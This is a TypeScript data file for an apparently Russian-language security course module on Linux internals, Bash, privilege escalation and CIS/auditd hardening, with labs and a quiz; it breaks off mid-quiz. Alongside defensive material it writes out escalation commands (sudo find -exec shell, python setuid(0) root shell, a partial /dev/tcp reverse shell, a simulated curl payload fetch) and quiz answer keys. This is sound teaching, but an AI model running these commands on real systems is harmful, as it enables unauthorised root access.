import type { CurriculumModule } from '../types';

export const MODULE_11_DATA: CurriculumModule = {
  moduleId: 'mod_11_linux_internals_bash_and_hardening',
  moduleNumber: 11,
  track: 'shared',
  sectorId: 2,
  title: 'Внутренности Linux, Bash-скриптинг и эскалация привилегий',
  subtitle: 'Потоки ввода-вывода, конвейеры grep/awk/sed, SUID, Capabilities, уязвимые cron/PATH, аудит auditd и харденинг по CIS Benchmark',
  estimatedMinutes: 65,
  examXp: 450,
  completionMessage: 'МОДУЛЬ 11 ЗАВЕРШЕН! Ты овладел тонкостями администрирования и аудита Linux: от управления потоками ввода-вывода и написания боевых Bash-пайплайнов до векторизации SUID/Capabilities и применения стандартов CIS Benchmark. Сектор 2 открыт для наступления!',
  lessons: [
    {
      lessonId: 'les_11_1',
      title: '11.1. Архитектура потоков Linux, конвейеры и текстовая обработка',
      screens: [
        {
          screenId: '11_1_s1',
          title: 'Стандартные потоки ввода-вывода (File Descriptors) и перенаправления',
          content: 'В операционной системе Linux соблюдается принцип «всё есть файл». Любой запущенный процесс при рождении получает три базовых файловых дескриптора (POSIX FD): stdin (0), stdout (1) и stderr (2). Управление этими потоками — основа автоматизации и анализа инцидентов.',
          bullets: [
            '**stdin (Дескриптор 0):** Стандартный поток ввода (по умолчанию клавиатура терминала). Принимает поток байтов при конвейеризации.',
            '**stdout (Дескриптор 1):** Стандартный поток вывода (экран терминала). Перенаправление оператором `>` перезаписывает файл, а `>>` дописывает в конец.',
            '**stderr (Дескриптор 2):** Поток диагностических сообщений и ошибок. Выводится отдельно от stdout для изоляции сбоев.',
            '**Идиомы перенаправления:** Конструкция `2>/dev/null` отбрасывает ошибки прав доступа (Permission Denied). Конструкция `2>&1` объединяет поток ошибок с потоком стандартного вывода, позволяя направлять весь вывод утилит в grep или файл.'
          ]
        },
        {
          screenId: '11_1_s2',
          title: 'Конвейеры (Pipes) и текстовые процессоры grep, awk, sed, cut, sort',
          content: 'Конвейер (Pipe `|`) соединяет stdout предшествующего процесса со stdin следующего без записи промежуточных данных на накопитель. Это превращает разрозненные утилиты Unix в мощную аналитическую фабрику обработки логов.',
          bullets: [
            '**grep / egrep (Global Regular Expression Print):** Фильтрация строк по шаблонам. Ключ `-v` инвертирует совпадение, `-E` включает расширенные регулярные выражения, `-i` игнорирует регистр, `-o` выводит только совпавшую часть.',
            '**awk:** Язык построчной обработки структурированных данных. По умолчанию разделяет строку по пробелам и табуляциям: `{print $1, $NF}` выводит первое и последнее поля.',
            '**sed (Stream Editor):** Потоковый редактор для замены подстрок. Конструкция `sed "s/http:\\/\\//https:\\/\\//g"` выполняет глобальную замену протокола.',
            '**cut, sort и uniq:** `cut -d: -f1` вырезает поля по разделителю; `sort -u` сортирует с удалением дубликатов; `sort | uniq -c | sort -nr` формирует частотный рейтинг событий лога.'
          ]
        }
      ],
      interactive: {
        type: 'cli_builder',
        title: 'Лаба 11.1: Сборка конвейеров фильтрации и анализа логов Linux',
        rounds: [
          {
            roundId: 'r11_1_1',
            title: 'Раунд 1: Сборка частотного рейтинга атакующих IP-адресов из веб-лога',
            scenario: 'Выделите первый столбец IP-адресов из лога access.log с помощью awk, отсортируйте, подсчитайте количество запросов с каждого IP и отберите топ-10',
            affinityTag: 'blue',
            terminalContext: 'Требуется обработать /var/log/nginx/access.log для выявления источника L7 DDoS.',
            targetCommand: "awk '{print $1}' /var/log/nginx/access.log | sort | uniq -c | sort -nr | head -n 10",
            tokensPool: ['awk', "'{print $1}'", '/var/log/nginx/access.log', '|', 'sort', '|', 'uniq', '-c', '|', 'sort', '-nr', '|', 'head', '-n', '10', 'tail', 'grep', 'cut'],
            successOutput: '  14201 198.51.100.42\n   8912 203.0.113.19\n   4120 192.0.2.77\n[+] Топ-10 источников аномального трафика успешно сформирован.',
            explanation: 'Конвейер извлекает IP-адрес через awk, сортирует для группировки, агрегирует частоту через uniq -c, повторно сортирует по убыванию (-nr) и ограничивает вывод первыми 10 строками.'
          },
          {
            roundId: 'r11_1_2',
            title: 'Раунд 2: Извлечение неудачных попыток входа SSH из /var/log/auth.log',
            scenario: 'Отфильтруйте строки с маркером "Failed password" из auth.log и извлеките уникальные IP-адреса переборщиков',
            affinityTag: 'blue',
            terminalContext: 'Аудит журнала аутентификации PAM/SSH на предмет попыток Brute-Force.',
            targetCommand: 'grep "Failed password" /var/log/auth.log | grep -E -o "([0-9]{1,3}\\.){3}[0-9]{1,3}" | sort -u',
            tokensPool: ['grep', '"Failed password"', '/var/log/auth.log', '|', 'grep', '-E', '-o', '"([0-9]{1,3}\\.){3}[0-9]{1,3}"', '|', 'sort', '-u', 'awk', 'cat', 'sed'],
            successOutput: '198.51.100.14\n198.51.100.55\n203.0.113.89\n[+] Извлечен список уникальных атакующих IP-адресов.',
            explanation: 'Первый grep отбирает строки неудачной аутентификации, второй grep с опцией -o вырезает строго совпавшие IPv4-октеты, а sort -u устраняет повторы.'
          },
          {
            roundId: 'r11_1_3',
            title: 'Раунд 3: Извлечение пользователей с интерактивным шеллом из /etc/passwd',
            scenario: 'Используйте cut для извлечения первого и седьмого полей из /etc/passwd с разделителем двоеточие и исключите учетные записи nologin/false',
            affinityTag: 'blue',
            terminalContext: 'Инвентаризация реальных учетных записей, имеющих доступ к командной строке.',
            targetCommand: 'cut -d: -f1,7 /etc/passwd | grep -v -E "(nologin|false)"',
            tokensPool: ['cut', '-d:', '-f1,7', '/etc/passwd', '|', 'grep', '-v', '-E', '"(nologin|false)"', 'awk', 'sort', 'cat'],
            successOutput: 'root:/bin/bash\ndeveloper:/bin/bash\nsecops:/bin/zsh\n[+] Отобраны только интерактивные пользователи хоста.',
            explanation: 'cut -d: -f1,7 извлекает логин и путь к шеллу, а grep -v инвертирует фильтр, отсекая системные сервисные учетки.'
          },
          {
            roundId: 'r11_1_4',
            title: 'Раунд 4: Подавление ошибок прав доступа при поиске конфигурационных файлов',
            scenario: 'Найдите все файлы с расширением .conf в каталоге /etc с перенаправлением ошибок доступа в /dev/null',
            affinityTag: 'blue',
            terminalContext: 'Поиск файлов конфигурации под непривилегированным пользователем.',
            targetCommand: 'find /etc -type f -name "*.conf" 2>/dev/null',
            tokensPool: ['find', '/etc', '-type', 'f', '-name', '"*.conf"', '2>/dev/null', 'grep', '1>&2', 'ls'],
            successOutput: '/etc/ssh/sshd_config.d/01-hardening.conf\n/etc/sysctl.d/99-security.conf\n/etc/audit/auditd.conf\n[+] Найдены файлы конфигурации без мусора Permission Denied.',
            explanation: 'Перенаправление дескриптора 2 (stderr) в псевдоустройство /dev/null отсекает предупреждения о недостатке прав чтения каталогов.'
          }
        ]
      }
    },
    {
      lessonId: 'les_11_2',
      title: '11.2. Векторы эскалации привилегий Linux: SUID, Capabilities и Cron',
      screens: [
        {
          screenId: '11_2_s1',
          title: 'Бит SUID/SGID и онлайн-библиотека векторов GTFOBins',
          content: 'Бит SUID (Set User ID, восьмеричное значение 4000) заставляет операционную систему исполнять бинарный файл с привилегиями его владельца (Owner), а не пользователя, запустившего процесс. Если файл принадлежит root и имеет флаг SUID, любая брешь в нем дает root-доступ.',
          bullets: [
            '**Поиск файлов с SUID:** `find / -perm -4000 -type f 2>/dev/null` — классическая команда первичной разведки хоста.',
            '**GTFOBins:** Общепризнанный каталог легитимных Unix-утилит (vim, find, bash, cp, less, env, nmap), которые при наличии SUID или прав в sudo позволяют выйти в интерактивный шелл root.',
            '**Опасности в sudo:** Команда `sudo -l` отображает список команд, разрешенных текущему пользователю. Наличие `(ALL) NOPASSWD: /usr/bin/find` позволяет выполнить `sudo find . -exec /bin/sh \\;` и немедленно стать root.'
          ]
        },
        {
          screenId: '11_2_s2',
          title: 'Расширенные полномочия POSIX Capabilities (cap_setuid, getcap)',
          content: 'Для ухода от всемогущего root ядро Linux начиная с версии 2.2 внедрило механизм Capabilities, разбивающий привилегии суперпользователя на независимые атомарные права (sub-privileges).',
          bullets: [
            '**cap_setuid:** Позволяет процессу менять свой реальный (RUID), эффективный (EUID) и сохраненный (SUID) идентификатор пользователя. Если `cap_setuid+ep` назначен интерпретатору python или perl, пользователь может выполнить сисколл `setuid(0)` и получить права root.',
            '**cap_net_bind_service:** Разрешает открывать привилегированные сетевые порты ниже 1024 без запуска всего демона от root.',
            '**cap_sys_admin:** «Новый root» — предоставляет доступ к монтированию файловых систем, загрузке eBPF и администрированию ядра.',
            '**Аудит прав:** `getcap -r / 2>/dev/null` рекурсивно находит все файлы с назначенными возможностями.'
          ]
        },
        {
          screenId: '11_2_s3',
          title: 'Уязвимости Cron, переменная PATH и небезопасный NFS (no_root_squash)',
          content: 'Помимо бинарников, критическими точками эскалации являются автоматические планировщики задач, порядок поиска исполняемых файлов и сетевые файловые хранилища.',
          bullets: [
            '**Уязвимый Cron:** Если задача в `/etc/crontab` выполняется от root, но ссылается на скрипт с правами на запись для обычного пользователя (writeable), атакующий может дописать в скрипт обратный шелл `bash -i >& /dev/tcp/...` или установку SUID на bash.',
            '**PATH Hijacking:** Если скрипт root вызывает утилиту без абсолютного пути (например, `tar` вместо `/usr/bin/tar`), и в переменной PATH каталог пользователя предшествует системным (`PATH=/tmp:$PATH`), созданный в /tmp бинарник tar исполнится от root.',
            '**NFS no_root_squash:** Опция в `/etc/exports`, отключающая принудительное понижение прав удаленного root в `nobody`. Позволяет смонтировать шару, скопировать туда бинарник `/bin/bash`, выставить `chmod +s` и запустить на целевом хосте.'
          ]
        }
      ],
      mediaSpec: {
        durationSec: 50,
        visualDescription: 'Анализ прав хоста Linux. Терминал выполняет поиск getcap -r / 2>/dev/null. Найден интерпретатор /usr/bin/python3 с правами cap_setuid+ep. Атакующий выполняет импорт модуля os и вызов os.setuid(0). Терминальный промпт $ мгновенно меняется на # root. В crontab обнаружен ежеминутный запуск резервной копии от root без абсолютного пути, что позволяет закрепиться через PATH.',
        voiceoverText: 'Linux традиционно делит мир на непривилегированных пользователей и всемогущего root с UID 0. Механизм Linux Capabilities позволяет дробить эти полномочия, но если утилите выдан cap_setuid, любой непривилегированный пользователь может стать root за одну строку кода. В сочетании с уязвимыми скриптами cron это дает гарантированный захват хоста.'
      },
      interactive: {
        type: 'log_inspector',
        title: 'Лаба 11.2: Инспекция артефактов эскалации прав Linux',
        cases: [
          {
            caseId: 'm11_log_1',
            title: 'Кейс 1: Обнаружение интерпретатора Python с опасной Capability cap_setuid',
            briefing: 'Изучите отчет утилиты getcap. Найдите строку с файлом, предоставляющим возможность манипуляции UID процесса.',
            affinityTag: 'red',
            artifactName: 'getcap_audit_dump.log',
            lines: [
              '/usr/bin/ping = cap_net_raw+ep',
              '/usr/sbin/traceroute6.iputils = cap_net_raw+ep',
              '/usr/bin/systemd-detect-virt = cap_dac_read_search+ep',
              '/usr/bin/python3.8 = cap_setuid+ep',
              '/usr/lib/x86_64-linux-gnu/gstreamer1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep',
              '/usr/bin/gnome-keyring-daemon = cap_ipc_lock+ep'
            ],
            targetLineIndex: 3,
            explanation: 'Строка 04 содержит интерпретатор /usr/bin/python3.8 с возможностью cap_setuid+ep. Вызов python3.8 -c "import os; os.setuid(0); os.system(\'/bin/bash\')" немедленно открывает сессию root.'
          },
          {
            caseId: 'm11_log_2',
            title: 'Кейс 2: Подозрительное правило sudoers без запроса пароля (GTFOBins)',
            briefing: 'Проанализируйте вывод команды sudo -l. Выделите строку с утилитой, позволяющей обойти ограничения через параметр -exec.',
            affinityTag: 'red',
            artifactName: 'sudo_l_output.txt',
            lines: [
              'Matching Defaults entries for developer on app-srv-01:',
              '    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin',
              'User developer may run the following commands on app-srv-01:',
              '    (ALL : ALL) ALL',
              '    (root) NOPASSWD: /usr/bin/find',
              '    (root) NOPASSWD: /usr/bin/systemctl status nginx'
            ],
            targetLineIndex: 4,
            explanation: 'Строка 05 разрешает запуск /usr/bin/find от root без пароля. Команда sudo find . -exec /bin/sh \\; запускает командный процессор с наивысшими правами.'
          },
          {
            caseId: 'm11_log_3',
            title: 'Кейс 3: Запуск небезопасного скрипта по расписанию cron от суперпользователя',
            briefing: 'Изучите системный файл /etc/crontab. Найдите строку с заданием root, вызывающим скрипт в общем каталоге /tmp.',
            affinityTag: 'blue',
            artifactName: 'etc_crontab_dump.log',
            lines: [
              'SHELL=/bin/sh',
              'PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin',
              '# m h dom mon dow user  command',
              '17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly',
              '25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )',
              '*  *    * * *   root    /bin/bash /tmp/nightly_sync.sh',
              '47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )'
            ],
            targetLineIndex: 5,
            explanation: 'Строка 06 запускает /tmp/nightly_sync.sh каждую минуту от имени root. Каталог /tmp общедоступен для записи, поэтому любой локальный пользователь может перезаписать скрипт и получить root-доступ.'
          },
          {
            caseId: 'm11_log_4',
            title: 'Кейс 4: Опасная конфигурация сетевой файловой системы NFS (no_root_squash)',
            briefing: 'Анализ файла /etc/exports. Выделите конфигурационную строку шары, не подавляющей привилегии удаленного пользователя root.',
            affinityTag: 'red',
            artifactName: 'etc_exports_nfs.conf',
            lines: [
              '# /etc/exports: the access control list for filesystems which may be exported',
              '/srv/public    192.168.1.0/24(ro,sync,all_squash)',
              '/var/backups   192.168.1.50(rw,sync,no_subtree_check,root_squash)',
              '/srv/shared    *(rw,sync,no_root_squash,no_subtree_check)',
              '/home/export   10.0.0.0/8(ro,async)'
            ],
            targetLineIndex: 3,
            explanation: 'Строка 04 содержит директиву no_root_squash для шары /srv/shared. Атакующий может смонтировать её с правами root на своей машине, создать файл с установленным SUID-битом и выполнить его на сервере.'
          }
        ]
      }
    },
    {
      lessonId: 'les_11_3',
      title: '11.3. Боевой Bash-скриптинг и безагентная автоматизация',
      screens: [
        {
          screenId: '11_3_s1',
          title: 'Специальные переменные, аргументы скрипта и проверка условий [[ ... ]]',
          content: 'Автоматизация задач Red и Blue Team требует уверенного владения синтаксисом оболочки Bash. Скрипт позволяет проводить быстрый аудит периметра, собирать артефакты и реагировать на инциденты без установки стороннего софта (Living off the Land).',
          bullets: [
            '**Позиционные параметры:** `$0` — имя скрипта, `$1..$9` — аргументы командной строки, `$#` — количество переданных параметров, `$@` — массив всех аргументов.',
            '**Специальные переменные:** `$?` — код возврата последней команды (0 = успех, ненулевой код = ошибка), `$$` — PID текущей сессии шелла.',
            '**Условные конструкции:** Расширенный синтаксис `[[ -f $FILE ]]` проверяет существование регулярного файла, `[[ -d $DIR ]]` — каталога, `[[ -z $VAR ]]` — пустую строку, `[[ -x $BIN ]]` — права исполнения.',
            '**Арифметические выражения:** Выполняются в конструкции `$(( a + b ))` или через утилиту `expr`.'
          ]
        },
        {
          screenId: '11_3_s2',
          title: 'Циклы for и while read, отладка bash -x и обработка списков',
          content: 'Пакетная обработка IP-адресов, хэшей и сетевых портов строится на циклах `for` и построчном чтении потоков через `while read -r`.',
          bullets: [
            '**Безагентный пинг-свип подсети:** `for ip in $(seq 1 254); do (ping -c 1 -W 1 10.10.10.$ip | grep "64 bytes" &); done` — параллельное сканирование всей подсети /24 штатными средствами за 2 секунды.',
            '**Чтение списков построчно:** Конструкция `while IFS= read -r line; do ... done < targets.txt` гарантирует корректное считывание строк с пробелами и спецсимволами.',
            '**Трассировка и отладка:** Запуск через `bash -x script.sh` или директива `set -x` выводит каждую выполняемую команду с подставленными значениями переменных. Директива `set -e` прерывает скрипт при первой же ошибке.'
          ]
        }
      ],
      interactive: {
        type: 'cli_builder',
        title: 'Лаба 11.3: Сборка боевых Bash-однострочников и циклов автоматизации',
        rounds: [
          {
            roundId: 'r11_3_1',
            title: 'Раунд 1: Безагентный пинг-свип сегмента подсети /24',
            scenario: 'Соберите цикл for на Bash для отправки одного ICMP-пакета с таймаутом 1 секунда на каждый адрес с 1 по 254 в сети 192.168.1.0/24',
            affinityTag: 'red',
            terminalContext: 'Требуется провести быструю инвентаризацию живых хостов без использования сканера Nmap.',
            targetCommand: 'for ip in $(seq 1 254) ; do ping -c 1 -W 1 192.168.1.$ip ; done',
            tokensPool: ['for', 'ip', 'in', '$(seq 1 254)', ';', 'do', 'ping', '-c', '1', '-W', '1', '192.168.1.$ip', ';', 'done', 'while', 'read', 'nmap', 'echo'],
            successOutput: 'PING 192.168.1.1 (192.168.1.1) 56(84) bytes of data.\n64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=0.412 ms\n[+] Обнаружен активный шлюз.',
            explanation: 'seq генерирует диапазон 1-254, а ping с флагами -c 1 и -W 1 быстро опрашивает узлы.'
          },
          {
            roundId: 'r11_3_2',
            title: 'Раунд 2: Проверка открытых портов SSH через Netcat в цикле',
            scenario: 'Соберите команду построчного чтения файла hosts.txt и проверки TCP-порта 22 утилитой nc в тихом режиме',
            affinityTag: 'red',
            terminalContext: 'Аудит доступности сервиса SSH на списке серверов.',
            targetCommand: 'while read -r host ; do nc -zv -w 1 $host 22 ; done < hosts.txt',
            tokensPool: ['while', 'read', '-r', 'host', ';', 'do', 'nc', '-zv', '-w', '1', '$host', '22', ';', 'done', '<', 'hosts.txt', 'for', 'cat'],
            successOutput: 'Connection to 10.10.10.15 22 port [tcp/ssh] succeeded!\n[+] Проверка сокетов завершена.',
            explanation: 'Конструкция while read -r построчно читает файл hosts.txt, а nc -zv тестирует доступность порта без передачи данных.'
          },
          {
            roundId: 'r11_3_3',
            title: 'Раунд 3: Трассировка выполнения подозрительного Bash-скрипта',
            scenario: 'Запустите скрипт updater.sh с флагом пошаговой отладки bash для просмотра подставляемых аргументов и скрытых сисколлов',
            affinityTag: 'blue',
            terminalContext: 'Анализ деобфусцированного сценария перед запуском в изолированной среде.',
            targetCommand: 'bash -x ./updater.sh --dry-run',
            tokensPool: ['bash', '-x', './updater.sh', '--dry-run', 'sh', '-v', 'chmod', 'sudo'],
            successOutput: '+ echo "Checking updates..."\n+ curl -s http://10.10.14.5/stage2.sh\n[!] Обнаружена попытка скрытой загрузки пейлоада!',
            explanation: 'Флаг -x (xtrace) заставляет шелл выводить каждую команду с префиксом + перед ее непосредственным выполнением.'
          },
          {
            roundId: 'r11_3_4',
            title: 'Раунд 4: Проверка кода возврата предыдущей команды',
            scenario: 'Проверьте значение переменной $? в условной конструкции Bash для определения успеха выполнения операции',
            affinityTag: 'blue',
            terminalContext: 'Проверка статуса завершения критической команды резервного копирования.',
            targetCommand: 'if [[ $? -eq 0 ]] ; then echo SUCCESS ; fi',
            tokensPool: ['if', '[[', '$?', '-eq', '0', ']]', ';', 'then', 'echo', 'SUCCESS', ';', 'fi', 'else', 'exit', 'test'],
            successOutput: 'SUCCESS\n[+] Статус 0 подтверждает успешное завершение процесса.',
            explanation: '$? хранит exit status предыдущей команды. Значение 0 в Linux означает завершение без ошибок.'
          }
        ]
      }
    },
    {
      lessonId: 'les_11_4',
      title: '11.4. Харденинг Linux по стандартам CIS Benchmark и аудит auditd',
      screens: [
        {
          screenId: '11_4_s1',
          title: 'Стандарты CIS Benchmark и параметры ядра sysctl для защиты от эксплойтов',
          content: 'Center for Internet Security (CIS) публикует индустриальные стандарты ужесточения конфигураций (Hardening Benchmarks). Настройка параметров ядра через `/etc/sysctl.d/99-security.conf` позволяет нейтрализовать целые классы атак памяти и сети.',
          bullets: [
            '**kernel.randomize_va_space = 2:** Полная рандомизация адресного пространства (ASLR). Рандомизирует стек, кучу, mmap и библиотеки, блокируя эксплуатацию Buffer Overflow.',
            '**fs.suid_dumpable = 0:** Запрещает создание дампов памяти (core dumps) для SUID-процессов, предотвращая извлечение учетных данных из памяти.',
            '**net.ipv4.tcp_syncookies = 1:** Защита от SYN-Flood атак: сервер не выделяет ресурсы под полуоткрытые сокеты, а кодирует состояние в TCP Sequence Number.',
            '**net.ipv4.ip_forward = 0 и icmp_echo_ignore_broadcasts = 1:** Отключение маршрутизации пакетов между интерфейсами и игнорирование широковещательного пинга (защита от Smurf-атак).'
          ]
        },
        {
          screenId: '11_4_s2',
          title: 'Ужесточение OpenSSH, PAM-модули и правила аудита auditd',
          content: 'SSH — главный вектор внешнего проникновения. Применение строгих политик и ведение детального журнала аудита системных вызовов через подсистему `auditd` превращает Linux в укрепленную крепость.',
          bullets: [
            '**Харденинг /etc/ssh/sshd_config:** `PermitRootLogin no`, `PasswordAuthentication no` (только ключи Ed25519), `MaxAuthTries 3`, `X11Forwarding no`.',
            '**Подсистема auditd:** Позволяет перехватывать системные вызовы на уровне ядра. Правило `-w /etc/shadow -p wa -k shadow_changes` генерирует немедленный алерт при любой попытке записи или изменения атрибутов файла хэшей.',
            '**Аудит выполнения команд:** Правило `-a always,exit -F arch=b64 -S execve -k command_execution` фиксирует каждый запущенный в системе процесс со всеми аргументами командной строки.'
          ]
        }
      ],
      interactive: {
        type: 'vector_triage',
        title: 'Лаба 11.4: Триаж мер харденинга Linux против векторов атак',
        scenarios: [
          {
            scenarioId: 's11_4_1',
            title: 'Сценарий 1: Противодействие атакам переполнения буфера (Buffer Overflow)',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context: 'На сервере обнаружены попытки эксплуатации бинарных уязвимостей в кастомных службах C++ через фиксированные адреса возврата.',
            options: [
              {
                optionId: 'opt_11_4_1_a',
                label: 'Активировать полный режим ASLR через kernel.randomize_va_space = 2 в sysctl',
                metricsBadge: 'Эффективность: 100% | Защита памяти',
                isOptimal: true,
                consequenceLog: 'Параметр sysctl применен. Адреса стека и библиотек рандомизируются при каждом запуске. Эксплойт вызывает аварийный сбой SIGSEGV без исполнения пейлоада.',
                explanation: 'ASLR со значением 2 рандомизирует стек, структуры mmap и кучу (brk), делая адреса непредсказуемыми для атакующего.'
              },
              {
                optionId: 'opt_11_4_1_b',
                label: 'Перезапустить службу с помощью systemctl restart',
                metricsBadge: 'Костыль: 0% | Без эффекта',
                isOptimal: false,
                consequenceLog: 'Служба перезапущена с прежними статическими адресами. Атакующий повторно запускает эксплойт и получает удаленный шелл.',
                explanation: 'Перезапуск уязвимого сервиса без изменения конфигурации ядра не устраняет причину эксплуатации.'
              }
            ]
          },
          {
            scenarioId: 's11_4_2',
            title: 'Сценарий 2: Нейтрализация перебора паролей SSH на пограничном бастионе',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context: 'В журнале auth.log фиксируется свыше 10 000 попыток подбора паролей в час на порт 22.',
            options: [
              {
                optionId: 'opt_11_4_2_a',
                label: 'Отключить аутентификацию по паролям (PasswordAuthentication no) и запретить вход root в sshd_config',
                metricsBadge: 'Эффективность: 100% | CIS Benchmark',
                isOptimal: true,
                consequenceLog: 'Вход по паролям полностью заблокирован. Демон SSH принимает только доверенные ключи Ed25519. Все попытки перебора отсекаются на этапе рукопожатия.',
                explanation: 'Отключение входа по паролям делает атаку Brute-Force абсолютно бессмысленной.'
              },
              {
                optionId: 'opt_11_4_2_b',
                label: 'Увеличить таймаут ClientAliveInterval до 3600 секунд',
                metricsBadge: 'Ошибка конфигурации: -5',
                isOptimal: false,
                consequenceLog: 'Увеличение таймаута привело к зависанию неактивных сессий атакующих и исчерпанию пула дескрипторов MaxStartups.',
                explanation: 'Увеличение таймаута усугубляет DoS-нагрузку и никак не блокирует перебор паролей.'
              }
            ]
          },
          {
            scenarioId: 's11_4_3',
            title: 'Сценарий 3: Аудит модификации файла паролей /etc/shadow через auditd',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context: 'Требуется мгновенно фиксировать факт несанкционированного изменения учетных записей или добавления rootkit-пользователей.',
            options: [
              {
                optionId: 'opt_11_4_3_a',
                label: 'Добавить правило auditctl: -w /etc/shadow -p wa -k shadow_tamper',
                metricsBadge: 'Эффективность: 100% | SIEM Telemetry',
                isOptimal: true,
                consequenceLog: 'Ядро регистрирует любое открытие /etc/shadow на запись (w) или изменение прав (a). Событие мгновенно направляется в SIEM с указанием PID и UID процесса.',
                explanation: 'Auditd на уровне ядра отслеживает файловые операции даже в том случае, если атакующий пытается действовать в обход стандартных утилит.'
              },
              {
                optionId: 'opt_11_4_3_b',
                label: 'Создавать резервную копию файла shadow раз в сутки через cron',
                metricsBadge: 'Задержка детекта: 24 часа',
                isOptimal: false,
                consequenceLog: 'Суточная копия не помогла: атакующий добавил бэкдор в 02:00 ночи и удалил его в 03:00 после выполнения задачи.',
                explanation: 'Периодический бэкап не дает оперативного обнаружения атаки в реальном времени.'
              }
            ]
          },
          {
            scenarioId: 's11_4_4',
            title: 'Сценарий 4: Защита от извлечения секретов из дампа памяти SUID-бинарников',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context: 'Локальный пользователь пытается вызвать аварийный останов SUID-приложения сигналом SIGSEGV для анализа файла core dump с хэшами.',
            options: [
              {
                optionId: 'opt_11_4_4_a',
                label: 'Установить fs.suid_dumpable = 0 в /etc/sysctl.conf',
                metricsBadge: 'Эффективность: 100% | Hardening Core',
                isOptimal: true,
                consequenceLog: 'Ядро блокирует создание файлов core dump для процессов с повышенными привилегиями. Секреты из оперативной памяти не сохраняются на диск.',
                explanation: 'Параметр fs.suid_dumpable=0 исключает утечку содержимого памяти привилегированных процессов непривилегированным пользователям.'
              },
              {
                optionId: 'opt_11_4_4_b',
                label: 'Очистить каталог /tmp через скрипт',
                metricsBadge: 'Костыль: 0% | Без эффекта',
                isOptimal: false,
                consequenceLog: 'Файл core dump был создан в текущем рабочем каталоге пользователя, а не в /tmp. Секреты утекли.',
                explanation: 'Очистка /tmp не решает проблему генерации дампов памяти в произвольных каталогах.'
              }
            ]
          }
        ]
      }
    }
  ],
  quiz: [
    {
      id: 'q11_1',
      question: 'Какой файловый дескриптор в операционной системе Linux соответствует стандартному потоку ошибок (stderr)?',
      options: ['0', '1', '2', '3'],
      correctIndex: 2,
      explanation: 'POSIX резервирует дескриптор 0 под stdin, 1 под stdout и 2 под stderr.',
      topicTags: ['linux-internals', 'file-descriptors']
    },
    {
      id: 'q11_2',
      question: 'Какая конструкция командной строки Bash объединяет поток стандартных ошибок (stderr) с потоком стандартного вывода (stdout)?',
      options: ['2>&1', '1>&2', '2>/dev/null', '&> /dev/zero'],
      correctIndex: 0,
      explanation: '2>&1 перенаправляет файловый дескриптор 2 (stderr) в дескриптор 1 (stdout).',
      topicTags: ['bash', 'redirection']
    },
    {
      id: 'q11_3',
      question: 'Какое восьмеричное значение прав доступа соответствует установленному флагу SUID на исполняемом файле?',
      options: ['4000', '2000', '1000', '0777'],
      correctIndex: 0,
      explanation: 'Бит SUID имеет восьмеричный вес 4000, SGID — 2000, Sticky Bit — 1000.',
      topicTags: ['linux-perms', 'suid']
    },
    {
      id: 'q11_4',
      question: 'Какая утилита Linux сканирует систему на наличие файлов с расширенными правами POSIX Capabilities?',
      options: ['getcap', 'setcap', 'capsh', 'auditctl'],
      correctIndex: 0,
      explanation: 'getcap -r / 2>/dev/null используется для рекурсивного чтения возможностей файлов.',
      topicTags: ['capabilities', 'audit']
    },
    {
      id: 'q11_5',
      question: 'Какое право POSIX Capabilities позволяет непривилегированному бинарнику менять UID процесса на 0 (root)?',
      options: ['cap_setuid', 'cap_net_raw', 'cap_dac_override', 'cap_chown'],
      correctIndex: 0,
      explanation: 'cap_setuid позволяет вызывать системный вызов setuid() и переключать EUID процесса на любого пользователя.',
      topicTags: ['capabilities', 'privilege-escalation']
    },
    {
      id: 'q11_6',
      question: 'Какая опция в файле /etc/exports отключает понижение прав удаленного суперпользователя на NFS-шаре до учетной записи nobody?',
      options: ['no_root_squash', 'root_squash', 'all_squash', 'anonuid=0'],
      correctIndex: 0,
      explanation: 'no_root_squash сохраняет права root клиента, что позволяет создать SUID-файл на шаре и эскалировать права.',
      topicTags: ['nfs', 'privilege-escalation']
    },
    {
      id: 'q11_7',
      question: 'Что содержит специальная переменная $? в командном интерпретаторе Bash сразу после выполнения утилиты?',
      options: [
        'Код возврата (exit status) последней завершенной команды (0 = успех)',
        'PID текущего процесса оболочки',
        'Количество переданных скрипту аргументов',
        'Имя текущего пользователя'
      ],
      correctIndex: 0,
      explanation: '$? хранит числовой код завершения команды: 0 означает успешное завершение, 1..255 — код ошибки.',
      topicTags: ['bash', 'scripting']
    },
    {
      id: 'q11_8',
      question: 'Какой ключ утилиты grep позволяет инвертировать условие поиска (выводить только не совпавшие строки)?',
      options: ['-v', '-i', '-E', '-c'],
      correctIndex: 0,
      explanation: 'Ключ -v (invert-match) исключает строки, соответствующие заданному регулярному выражению.',
      topicTags: ['grep', 'cli-tools']
    },
    {
      id: 'q11_9',
      question: 'Какой параметр ядра в /etc/sysctl.conf активирует максимальный уровень рандомизации адресного пространства (ASLR)?',
      options: [
        'kernel.randomize_va_space = 2',
        'kernel.randomize_va_space = 1',
        'fs.suid_dumpable = 2',
        'kernel.aslr = on'
      ],
      correctIndex: 0,
      explanation: 'Значение 2 включает полную рандомизацию стека, структур mmap и кучи (brk).',
      topicTags: ['aslr', 'sysctl', 'hardening']
    },
    {
      id: 'q11_10',
      question: 'Какая директива в /etc/sysctl.conf запрещает генерацию дампов памяти для процессов с битом SUID?',
      options: [
        'fs.suid_dumpable = 0',
        'kernel.core_pattern = /dev/null',
        'fs.protected_regular = 1',
        'kernel.dmesg_restrict = 1'
      ],
      correctIndex: 0,
      explanation: 'fs.suid_dumpable = 0 блокирует создание coredump привилегированных процессов, исключая утечку секретов.',
      topicTags: ['hardening', 'sysctl']
    },
    {
      id: 'q11_11',
      question: 'Какой онлайн-проект служит главным справочником по обходу ограничений и эскалации прав через утилиты Unix в sudo/SUID?',
